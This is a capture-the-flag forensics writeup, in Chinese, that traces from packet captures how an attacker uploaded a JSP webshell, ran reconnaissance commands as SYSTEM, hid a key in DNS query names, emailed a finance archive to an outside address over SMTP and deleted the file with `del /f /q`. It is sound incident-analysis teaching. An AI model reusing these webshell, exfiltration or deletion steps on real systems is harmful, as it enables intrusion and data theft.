# ISCTF 2026 — Other「夜班备份」Writeup

## Flag

```
ISCTF{N1ght_Sh1ft_B4ckup_2026}
```

## 攻击链总览

| 阶段 | 手法 | 证据 |
|---|---|---|
| 进入内网 | OA 上传接口传 JSP 木马 | `POST /oa/upload.jsp`，10.24.8.37 → 10.24.8.20:8080 |
| 命令通道 | `shell.jsp`，`pass=OA_S3ss10n_2026`，`data`=Base64 命令，回显 Base64 | 同一 TCP 流 49871 |
| 侦察 | `whoami` / `hostname` / `dir D:\backup` / `type backup_note.txt` | 回显：`nt authority\system`、`OA-APP01` |
| 取密钥 | DNS TXT 查询 `t01/t02/t03-*.sync.oa-cdn.com` | 帧 1369–1378 |
| 外带 | SMTP 发信，附件 `finance_2026Q3.7z`（base64） | 10.24.8.37 → 10.24.8.25:25 |
| 清痕 | `del /f /q D:\backup\finance_2026Q3.7z` | webshell 最后一条命令 |

## 1. 定位攻击者

```bash
tshark -r night_shift.pcap -Y http.request -T fields -e ip.src -e http.request.method -e http.request.uri
```

其他主机只有正常的 `GET /oa/...`；只有 **10.24.8.37** 有 `POST /oa/upload.jsp` 和连续的 `POST /oa/shell.jsp`。

## 2. 解 webshell 流量

`tshark -q -z follow,tcp,ascii,10.24.8.37:49871,10.24.8.20:8080` 拿到完整会话。上传的 `shell.jsp` 逻辑：`data` Base64 解码后 `cmd.exe /c` 执行，结果 GBK→UTF-8 后 Base64 返回。

逐条解码：

| 命令 | 回显 |
|---|---|
| `whoami` | `nt authority\system` |
| `hostname` | `OA-APP01` |
| `cd /d D:\backup && dir` | `finance_2026Q3.7z`（238 B）、`backup_note.txt`（186 B） |
| `type D:\backup\backup_note.txt` | 见下 |
| `powershell -c "Get-ChildItem D:\backup \| Select-Object Name,Length"` | 同上 |
| `del /f /q D:\backup\finance_2026Q3.7z` | （空） |

`backup_note.txt`：

```
Q3 backup password = DNS key + "@" + task code
DNS key: sync.oa-cdn.com (TXT, base32, 3 chunks, tNN order)
Task code: OA-1028
```

## 3. DNS 里的密钥

```bash
tshark -r night_shift.pcap -Y dns -T fields -e dns.qry.name | sort -u | grep oa-cdn
```

```
t01-JYYWO2DUL.sync.oa-cdn.com
t02-5JWQMLGOR.sync.oa-cdn.com
t03-PTEMBSGY.sync.oa-cdn.com
```

按 tNN 顺序拼接 `JYYWO2DUL5JWQMLGORPTEMBSGY`，补 `=` 后 Base32 解码 → `N1ght_Sh1ft_2026`。

压缩包密码：`N1ght_Sh1ft_2026@OA-1028`

（有趣的是密钥藏在**查询名**里，TXT 应答内容只是 `ok`。）

## 4. 找到外带的文件

ICMP 全是标准 `abcdefg...` ping，NTP 也正常。攻击者主机 10.24.8.37 有一条 SMTP 会话（源端口 50321）：

```
MAIL FROM:<zhang.y@oa.local>
RCPT TO:<finance.archive@example.com>
Subject: Re: Q3 backup
Content-Type: application/x-7z-compressed; name="finance_2026Q3.7z"
Content-Transfer-Encoding: base64
N3q8ryccAASz9jQ8oAAAAAAA...
```

即以「正常业务邮件」伪装把备份发到外部邮箱。base64 解码后正好 **238 字节**，与 `dir` 输出一致。

## 5. 解压

```bash
7z x -p'N1ght_Sh1ft_2026@OA-1028' finance_2026Q3.7z
cat flag.txt
# ISCTF{N1ght_Sh1ft_B4ckup_2026}
```

## 要点

- 流量很多是背景噪声（多台主机重复访问 OA、ping、NTP、另一条大 SMTP），先用「谁在 POST」锁定攻击源；
- 密码由「文件里的提示 + DNS 隧道 + 任务编号」三段拼成，缺一段都解不开。
